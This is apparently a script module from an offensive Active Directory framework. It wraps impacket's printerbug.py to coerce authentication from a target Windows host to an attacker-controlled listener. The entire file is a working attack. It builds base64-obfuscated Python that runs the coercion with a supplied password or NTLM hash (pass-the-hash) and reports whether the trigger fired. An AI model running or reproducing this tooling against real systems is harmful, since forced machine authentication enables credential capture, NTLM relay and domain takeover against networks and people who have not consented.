// coerce_printerbug.rhai - coerce auth via printerbug (impacket).
// args: panel listener_host target_host domain user secret [pipe(1)]

let venv = "./data/ad_bridge";
let listener = args[1];
let host = args[2];
let domain = args[3];
let user = args[4];
let secret = args[5];
if listener == "" || host == "" {
    return "ERROR usage: coerce_printerbug panel listener_host target_host domain user secret";
}
let b64_venv = internal_base64_encode(venv);
let b64_listener = internal_base64_encode(listener);
let b64_host = internal_base64_encode(host);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess\nvenv, listener, host, domain, user, secret = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_listener + "\")" + ", " + "_b64d(\"" + b64_host + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'printerbug.py'))\nif not ex:\n    print('COERCE_ERR printerbug.py not found - run ad_bridge_setup'); sys.exit(0)\nauth = domain + '/' + user\ncmd = [sys.executable, ex[0], auth + '@' + host, listener]\nif secret.startswith('rc4:'):\n    cmd += ['-hashes', ':' + secret[4:]]\nelse:\n    pw = secret[3:] if secret.startswith('pw:') else secret\n    cmd[2] = auth + ':' + pw + '@' + host\nr = subprocess.run(cmd, capture_output=True, text=True, timeout=90)\nif r.returncode == 0:\n    print('COERCE_OK triggered (check the listener)')\nelse:\n    tail = (r.stderr or r.stdout or '').strip().splitlines()\n    print('COERCE_ERR ' + (tail[-1] if tail else 'failed')[:300])\n";
return internal_python_in_venv(venv, code);
